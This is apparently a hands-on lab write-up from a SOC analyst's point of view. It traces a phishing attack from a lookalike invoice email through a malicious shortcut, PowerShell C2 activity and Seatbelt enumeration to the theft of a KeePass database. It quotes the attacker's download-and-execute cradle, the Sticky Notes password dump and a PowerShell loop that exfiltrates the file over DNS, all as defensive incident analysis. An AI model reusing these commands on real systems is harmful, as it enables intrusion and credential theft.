<div align="center">

# 🎣 PHISHING TO EXFILTRATION INVESTIGATION

**`> OPEN THE MAIL. FOLLOW THE SHELL. REBUILD THE STOLEN FILE.`**

![type](https://img.shields.io/badge/type-hands--on%20lab-9b5de5?style=for-the-badge&labelColor=000000)
![role](https://img.shields.io/badge/role-SOC%20analyst-9b5de5?style=for-the-badge&labelColor=000000)
![tools](https://img.shields.io/badge/tools-jq%20%7C%20tshark%20%7C%20Wireshark-9b5de5?style=for-the-badge&labelColor=000000)
![status](https://img.shields.io/badge/status-pwned-9b5de5?style=for-the-badge&labelColor=000000)

</div>

---

## `$ whoami`

Write-up of an investigation that follows one targeted phishing attack from the **email** to the **stolen data**. A finance employee, Julianne, at *Quick Logistics LLC* received a follow-up about an unpaid invoice from a business partner. The attachment was malicious and compromised her workstation, and several colleagues reported the same email.

Three artefacts are provided:

| File | What it is |
|------|------------|
| `dump.eml` | the phishing email |
| `powershell.json` | PowerShell script-block logs (Event ID 4104) from her workstation, converted from `.evtx` to JSON |
| `capture.pcapng` | a 48 MB packet capture from the same workstation |

The work is done in a Linux terminal with `grep`, `unzip`, `lnkparse`, `jq`, `base64`, `tshark` and Wireshark.

## `$ cat findings.txt`

| Question | Finding |
|----------|---------|
| Sender | `agriffin@bpakcaging.xyz` (lookalike of "B Packaging Inc.") |
| Victim | `julianne.westcott@hotmail.com` |
| Mail relay | **Elastic Email** |
| Attachment | `Invoice.zip` with `Invoice_20230103.lnk`, password `Invoice2023!` |
| Payload | hidden PowerShell: `iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')` |
| Attacker domains | `files.bpakcaging.xyz` (file hosting) and `cdn.bpakcaging.xyz:8080` (C2) |
| Enumeration tool | **Seatbelt** (`sb.exe`) |
| Data stolen | `protected_data.kdbx`, a **KeePass** database |
| Master password source | a **Sticky Notes** note |
| Exfiltration | **DNS** (`nslookup`), hex encoded |

## 📑 Table of contents

- [🧰 1. The artefacts](#-1-the-artefacts)
- [📧 2. Email analysis](#-2-email-analysis)
- [🪝 3. The attachment](#-3-the-attachment)
- [💻 4. What PowerShell did](#-4-what-powershell-did)
- [🌐 5. The network side](#-5-the-network-side)
- [🔑 6. Recovering the master password](#-6-recovering-the-master-password)
- [🗃️ 7. Rebuilding the stolen file](#-7-rebuilding-the-stolen-file)
- [🕒 Timeline](#-timeline)
- [🔍 Useful commands](#-useful-commands)
- [🧾 Indicators of compromise](#-indicators-of-compromise)
- [🧭 MITRE ATT&CK mapping](#-mitre-attck-mapping)
- [💡 Takeaways](#-takeaways)

---

## 🧰 1. The artefacts

```bash
cd /home/ubuntu/Desktop/artefacts
ls -la
```

![Artefacts](images/01-artefacts-listing.png)

`capture.pcapng` (50.6 MB), `dump.eml`, `powershell.evtx` with its JSON conversion `powershell.json`, and the `evtx2json` converter.

---

## 📧 2. Email analysis

```bash
grep -iE "^(from|to|reply-to|return-path|subject):|d=|list-unsubscribe" dump.eml
```

![Email headers](images/02-email-headers.png)

| Header | Value |
|--------|-------|
| From / Reply-To / Return-Path | `Arthur Griffin <agriffin@bpakcaging.xyz>` |
| To | `Julianne Westcott <julianne.westcott@hotmail.com>` |
| Subject | `Collection for Quick Logistics LLC - Jan 2023` |
| DKIM `d=` (1) | `bpakcaging.xyz` |
| DKIM `d=` (2) | **`elasticemail.com`** |
| `List-Unsubscribe` | tracking links on `tracking.bpakcaging.xyz` |

Points to notice:

- The sender domain `bpakcaging.xyz` imitates the real partner, *B Packaging Inc.* The letters are changed and the `.xyz` top level domain is unusual for a company.
- The message has **two DKIM signatures**. The second one, `d=elasticemail.com`, shows the mail was sent through a **third-party relay**, **Elastic Email**. That is how the mail passed authentication while coming from a throwaway domain.
- `From`, `Reply-To` and `Return-Path` all match, so replying would go to the attacker as well.

### The body

The body is read by extracting the parts with Python's `email` module:

![Email body and attachment](images/03-email-body-and-attachment.png)

> "...kindly see the attached document. You may use this code to view the encrypted file: **Invoice2023!**"

The attachment is saved as `Invoice.zip`, and the sender provides its password. An **encrypted archive** is a common trick: mail gateways cannot scan the content, and the password in the text gives the message a look of legitimacy.

---

## 🪝 3. The attachment

```bash
unzip -P 'Invoice2023!' Invoice.zip && ls
```

![unzip](images/04-unzip-invoice-lnk.png)

The archive contains one file, **`Invoice_20230103.lnk`**. A shortcut file named like an invoice, with a date, is not a document.

```bash
lnkparse Invoice_20230103.lnk | grep -i -A3 "command line arguments"
```

![lnkparse](images/05-lnkparse-command-line.png)

```
Command line arguments: -nop -windowstyle hidden -enc aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABp...
Icon location: C:\Users\Administrator\Desktop\excel.ico
```

- `-nop -windowstyle hidden -enc` runs PowerShell with no profile, no window, and an **encoded command**.
- The icon is an Excel icon, so the shortcut looks like a spreadsheet.

The encoded block is Base64 of UTF-16 text (PowerShell's `-enc` expects UTF-16LE, which is why a plain `base64 -d` shows a letter followed by a null byte). To decode it, paste the block after `-enc` and convert from UTF-16:

```bash
echo 'aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AYgBwAGEAawBjAGEAZwBpAG4AZwAuAHgAeQB6AC8AdQBwAGQAYQB0AGUAJwApAA==' | base64 -d | iconv -f UTF-16LE -t UTF-8
```

Decoded:

```
iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')
```

A one line **download cradle**: fetch a script from the attacker's server and run it directly in memory with `iex`.

---

## 💻 4. What PowerShell did

Each event of `powershell.json` carries the fields below, and `ScriptBlockText` holds the commands:

```bash
cat powershell.json | jq -s '.[0]' | head -40
```

![Log structure](images/07-powershell-log-structure.png)

`Timestamp`, `Hostname` (`QL-WKSTN-5693`), `EventID` 4104, `ScriptBlockText` and others. Some events have no script text, which later breaks a plain `jq test()`.

### Domains

```bash
grep -oE "https?://[A-Za-z0-9./_:?=-]+" powershell.json | sort | uniq -c | sort -rn | head -30
```

![URLs in the log](images/06-powershell-log-urls.png)

Three tools are fetched: `/update`, `/sb.exe` and `/sq3.exe` from `files.bpakcaging.xyz`, plus a public `Invoke-Seatbelt.ps1` from GitHub. The C2 host does not appear as a URL, so a broader search is used:

```bash
grep -oiE "[a-z0-9.-]*bpakcaging[a-z0-9.:/_-]*" powershell.json | sort | uniq -c | sort -rn
```

![Domains and sb.exe](images/08-attacker-domains-and-sb-exe.webp)

| Domain | Role |
|--------|------|
| `files.bpakcaging.xyz` | hosts `update`, `sb.exe`, `sq3.exe` |
| `cdn.bpakcaging.xyz:8080` | C2 |

`line.bpakcaging.xyz` that also appears is not a third domain: `line` is a variable used later in the exfiltration command.

### Enumeration

```
iwr http://files.bpakcaging.xyz/sb.exe -outfile sb.exe;pwd
.\sb.exe all;pwd
.\sb.exe system;pwd
.\sb.exe;pwd
.\sb.exe -group=all;pwd
```

`sb.exe` takes `all`, `system` and `-group=all`, which is the command syntax of **Seatbelt**, a host enumeration tool. The decoded C2 output in section 5 prints Seatbelt's own help text, which confirms it.

### Stealing the credentials

The cleaned history around the interesting commands, from:

```bash
jq -s -r 'sort_by(.Timestamp)|.[]|select((.ScriptBlockText // "")|test("sq3|kdbx|nslookup|dns|Compress|ToBase64|hex"; "i"))|"\(.Timestamp[11:19]) \(.ScriptBlockText)"' powershell.json | cut -c1-260
```

![sq3, Sticky Notes and exfiltration](images/09-sq3-stickynotes-kdbx-exfiltration.png)

```
17:19:06 ls C:\Users\j.westcott\Documents\protected_data.kdbx;pwd
17:23:38 iwr http://files.bpakcaging.xyz/sq3.exe -outfile sq3.exe;pwd
17:24:12 .\sq3.exe AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\;pwd
17:25:38 .\Music\sq3.exe AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite "SELECT * from NOTE limit 100";pwd
17:31:48 $file='protected_data.kdbx'; $destination = "167.71.211.113"; $bytes = [System.IO.File]::ReadAllBytes($file);;pwd
17:32:15 $file='C:\Users\j.westcott\Documents\protected_data.kdbx'; ... ReadAllBytes($file);;pwd
17:32:23 $hex = ($bytes|ForEach-Object ToString X2) -join '';;pwd
17:32:41 $split = $hex -split '(\S{50})'; ForEach ($line in $split) { nslookup -q=A "$line.bpakcaging.xyz" $destination;} echo "Done";;pwd
```

| Step | What it means |
|------|---------------|
| `ls ...protected_data.kdbx` | the attacker finds a **KeePass** database (`.kdbx` is the KeePass 2.x format) |
| `sq3.exe` | a SQLite command line client, downloaded to read a database |
| `...StickyNotes...\LocalState\plum.sqlite` | the full path is `C:\Users\j.westcott\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`, the **Microsoft Sticky Notes** database; `SELECT * from NOTE` dumps all notes |
| `ReadAllBytes` | the KeePass file is read into memory |
| `ToString X2` | each byte becomes two **hex** characters |
| `-split '(\S{50})'` | the hex is cut into 50 character chunks |
| `nslookup -q=A "$line.bpakcaging.xyz" 167.71.211.113` | each chunk is sent as the **subdomain of a DNS query** to the attacker's server |

In the log the Sticky Notes path is relative to `C:\Users\j.westcott\`, and the full path above is that profile folder joined with the path from the command.

---

## 🌐 5. The network side

```bash
tshark -r capture.pcapng -Y "http.response" -T fields -e ip.src -e http.server | sort | uniq -c | sort -rn | head -5
tshark -r capture.pcapng -Y "http.request"  -T fields -e ip.dst -e http.request.method -e http.host | sort | uniq -c | sort -rn | head -10
tshark -r capture.pcapng -Y 'dns.qry.name contains "bpakcaging"' -T fields -e frame.protocols | sort | uniq -c | sort -rn | head -3
```

![Servers, methods and protocol](images/10-network-servers-methods-protocol.png)

| Finding | Value |
|---------|-------|
| File server | `167.71.211.113`, banner `SimpleHTTP/0.6 Python/3.10.7`: a Python `http.server`, three requests |
| C2 | `159.89.205.40:8080` (`cdn.bpakcaging.xyz`), banner `Apache/2.4.1` |
| C2 methods | **887 GET** and **42 POST** |
| Exfiltration protocol | **DNS** (`eth:ethertype:ip:udp:dns`), 566 packets to `bpakcaging` names |

The C2 works like a polling loop: the implant **GETs** to receive the next command (887 times) and **POSTs** the output back (42 times).

### Reading the POST bodies

![Wireshark POST requests](images/11-wireshark-c2-post-requests.webp)

Filtering `http.request.method=="POST" && http.host contains "cdn.bpakcaging"` gives 42 requests to `/27fe2489`, sent with `WindowsPowerShell` as user agent and content type `application/x-www-form-urlencoded`.

![POST body](images/12-wireshark-post-body-decimal-codes.png)

The form value is not text but a **list of decimal character codes**: `13 13 10 13 10 80 97 116 104 32 ...` is `\r\r\n\r\nPath `. Decoding as hex or Base64 gave garbage, so the first thing to settle is the real encoding. All 42 bodies are decoded with:

```bash
tshark -r capture.pcapng -Y 'http.request.method=="POST" && http.host contains "cdn.bpakcaging"' \
  -T fields -e frame.time_relative -e http.file_data | python3 -c '
import sys
out=[]
for l in sys.stdin:
    t,_,d=l.rstrip("\n").partition("\t")
    s="".join(chr(int(n)) for n in d.split() if n.isdigit() and int(n)<256)
    out.append("=== "+t+"\n"+s)
open("c2_output.txt","w").write("\n".join(out))'
```

The result is a readable transcript of every command output, including the full Seatbelt report (its usage text mentions `Seatbelt.exe <Command>`), which confirms the tool.

---

## 🔑 6. Recovering the master password

The decoded transcript `c2_output.txt` is long, and a plain `grep` for `password` also matches the Seatbelt help text. It is more useful to split the file into its blocks (each starts with `=== <time>`) and print only the lines that look like credentials. The script is saved to a file so the shell does not interfere with the backslashes and the `|` in the pattern:

```bash
cat > find_note.py <<'EOF'
import re
t = open("c2_output.txt", errors="ignore").read()
for b in t.split("=== "):
    if re.search(r"plum|Sticky|NOTE|\\Id=|Master|password", b, re.I):
        print("--- block", b[:12].strip().replace("\n", " "), "len", len(b))
        for line in b.splitlines():
            if re.search(r"master|password|\\Id=|keepass|kdbx", line, re.I):
                print("   ", line[:200])
EOF
python3 find_note.py | head -60
```

Most blocks are Seatbelt output. Two matter: the `CredEnum` block, and a short block near the end (about 1374 seconds into the capture) that holds the Sticky Notes rows. Two password-like values come out:

![Sticky note master password](images/13-sticky-note-master-password.webp)

| Where | Value | Meaning |
|-------|-------|---------|
| Windows Credential Manager (`CredEnum` block) | `Invoice2023!?` | a stored credential, similar to the archive password but **not** the KeePass one |
| Sticky Notes database | note titled **`Master Password`**, content `%p9^3!lL^Mz47E2GaT^y` | the KeePass master password |

The Sticky Notes dump lists the notes as `\id=<guid> <text>`:

```
\id=868150bd-... Master Password
\id=ad8b52f0-... %p9^3!lL^Mz47E2GaT^y|ManagedPosition=DeviceId:...;Position=1106,43;Size=320,...
```

The title is `Master Password`, and the text after the second `\id=` up to the `|` is its content. The part after `|` is window position metadata. The employee kept the password of her password manager in a plain sticky note, and the attacker read it with a SQLite client.

---

## 🗃️ 7. Rebuilding the stolen file

Each DNS query carries 50 hex characters in its first label, and queries may repeat. Keeping the unique first labels in order, joining them and converting hex back to bytes recreates the file:

```bash
tshark -r capture.pcapng -Y 'dns.qry.name contains "bpakcaging.xyz" && ip.dst==167.71.211.113' \
  -T fields -e dns.qry.name | awk -F. '{print $1}' | awk '!seen[$0]++' | tr -d '\n' | xxd -r -p > protected_data.kdbx
ls -la protected_data.kdbx; file protected_data.kdbx
```

![Rebuilt kdbx](images/14-kdbx-rebuilt-from-dns.png)

```
-rw-r--r-- 1 ubuntu ubuntu 2206 protected_data.kdbx
protected_data.kdbx: Keepass password database 2.x KDBX
```

The file is **2206 bytes** and `file` recognises it as a KeePass 2.x database, so the exfiltration over DNS is fully recoverable from the capture.

### Opening it

The analysis machine has no internet, so the file was copied out as Base64 text (`base64 -w0`), rebuilt on another machine (same size, 2206 bytes, KeePass signature `03 D9 A2 9A`), and opened offline with the `pykeepass` library and the master password from the sticky note:

```python
from pykeepass import PyKeePass
kp = PyKeePass('protected_data.kdbx', password='<master password from the sticky note>')
for e in kp.entries:
    print(e.group.name, e.title, e.username, e.custom_properties)
```

```
GROUP: Homebanking
TITLE: Company Card
CUSTOM: {'Account Number': '4024007128269551', 'CVV': '970', 'Expiration Date': '3/2028', 'Name': 'Quick Logistics LLC'}

GROUP: Recycle Bin   TITLE: Sample Entry #2   USER: Michael321   (KeePass default sample)
GROUP: Recycle Bin   TITLE: Sample Entry      USER: User Name    (KeePass default sample)
```

The database contained a **company card** entry: card number `4024007128269551`, CVV `970`, expiry `3/2028`, holder `Quick Logistics LLC` (lab data). The other two entries are default KeePass samples. The impact is real in a genuine incident: a company payment card, with its CVV, was stolen.

---

## 🕒 Timeline

Times are from the PowerShell log (UTC, 13 January 2023).

| Time | Event |
|------|-------|
| 09:25 | Phishing email sent through Elastic Email |
| 17:12 | First script-block event on `QL-WKSTN-5693` |
| 17:14:33 | `sb.exe` (Seatbelt) downloaded |
| 17:15:06 to 17:15:49 | Seatbelt runs with `all`, `system`, `-group=all` |
| 17:19:06 | `protected_data.kdbx` located |
| 17:23:38 | `sq3.exe` downloaded |
| 17:24:12 to 17:25:38 | Sticky Notes database opened and all notes read |
| 17:31:48 to 17:32:23 | KeePass file read and converted to hex |
| 17:32:41 | Hex chunks sent by DNS to `167.71.211.113`: exfiltration |

---

## 🔍 Useful commands

| Goal | Command |
|------|---------|
| Mail headers | `grep -iE "^(from\|to\|reply-to\|return-path\|subject):\|d=\|list-unsubscribe" dump.eml` |
| Extract an attachment | `python3 -c "import email; ..."` or open the `.eml` in a mail client |
| Open an encrypted zip | `unzip -P '<password>' file.zip` |
| Read a shortcut | `lnkparse file.lnk \| grep -i -A3 "command line arguments"` |
| Decode a PowerShell `-enc` | Base64 decode, then read as UTF-16 |
| One log event | `jq -s '.[0]' powershell.json` |
| Commands in order | `jq -s -r 'sort_by(.Timestamp)\|.[]\|"\(.Timestamp[11:19]) \(.ScriptBlockText)"'` |
| Skip empty fields | use `(.Field // "")` before `test()` |
| Servers in a capture | `tshark -Y "http.response" -T fields -e ip.src -e http.server` |
| Requests by method | `tshark -Y "http.request" -T fields -e ip.dst -e http.request.method -e http.host` |
| DNS names | `tshark -Y 'dns.qry.name contains "<domain>"' -T fields -e dns.qry.name` |

---

## 🧾 Indicators of compromise

| Type | Value | Context |
|------|-------|---------|
| Email | `agriffin@bpakcaging.xyz` | sender |
| Domain | `bpakcaging[.]xyz` | imitates B Packaging Inc. |
| Domain | `files.bpakcaging[.]xyz` | tool hosting: `/update`, `/sb.exe`, `/sq3.exe` |
| Domain | `cdn.bpakcaging[.]xyz:8080` | C2, `159.89.205.40`, URI `/27fe2489` |
| IP | `167.71.211.113` | file server and DNS exfiltration target |
| Relay | `elasticemail[.]com` | DKIM signer |
| File | `Invoice.zip` (password `Invoice2023!`) | delivery |
| File | `Invoice_20230103.lnk` | malicious shortcut, Excel icon |
| Command | `-nop -windowstyle hidden -enc ...` | PowerShell launcher |
| Tools | `sb.exe` (Seatbelt), `sq3.exe` (SQLite client) | enumeration and database reading |
| File | `...\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` | read for the master password |
| File | `C:\Users\j.westcott\Documents\protected_data.kdbx` | exfiltrated |
| Pattern | `<50 hex chars>.bpakcaging.xyz` over DNS | exfiltration |
| Host / user | `QL-WKSTN-5693` / `j.westcott` | affected |

## 🧭 MITRE ATT&CK mapping

| Tactic | Technique |
|--------|-----------|
| Initial Access | T1566.001 Phishing: Spearphishing Attachment |
| Execution | T1204.002 User Execution: Malicious File (the `.lnk`) |
| Execution | T1059.001 PowerShell |
| Defense Evasion | T1027 Obfuscated Files or Information (encoded command, encrypted archive) |
| Command and Control | T1105 Ingress Tool Transfer |
| Command and Control | T1071.001 Web Protocols (HTTP polling, POST output) |
| Discovery | T1082 System Information Discovery, T1083 File and Directory Discovery (Seatbelt, `ls`) |
| Credential Access | T1552.001 Credentials In Files (Sticky Notes) |
| Collection | T1005 Data from Local System |
| Exfiltration | T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol (DNS) |
| Exfiltration | T1132 Data Encoding (hex chunks) |

## 💡 Takeaways

- **Read the email headers.** A lookalike domain, a relay in the second DKIM signature and a password in the body told most of the story before any file was opened.
- **Encrypted attachments hide from scanners.** A password in the message text is a red flag, not a reassurance.
- **A shortcut is not a document.** An `.lnk` with a spreadsheet icon and `-enc -windowstyle hidden` arguments is a launcher.
- **Decode with the right encoding.** The C2 output was decimal character codes, and guessing hex and Base64 first cost time. Look at the raw field before decoding.
- **`jq` and a clean sort rebuild the attack.** Sorting script blocks by time and filtering on a few keywords gave the whole story in about 20 lines.
- **Two sources, one story.** The endpoint log showed the commands, and the capture showed the same data leaving, and in the end the stolen file could be rebuilt from DNS queries alone.
- **Password managers are only as safe as their master password.** Here it was stored in a sticky note.
- **DNS is a data channel.** Long, high entropy subdomains sent to one server are exfiltration, and this one was recovered byte for byte.
- **Detection ideas:** alert on `.lnk` files inside archives, on PowerShell with `-enc -windowstyle hidden`, on `iwr` and `downloadstring` to newly seen domains, on reads of `plum.sqlite`, on `nslookup` loops with long subdomains, and on DNS queries to a single resolver with very long labels.

---

<div align="center">

`exploitcartel` ⚡ `open-the-mail-follow-the-shell`

</div>
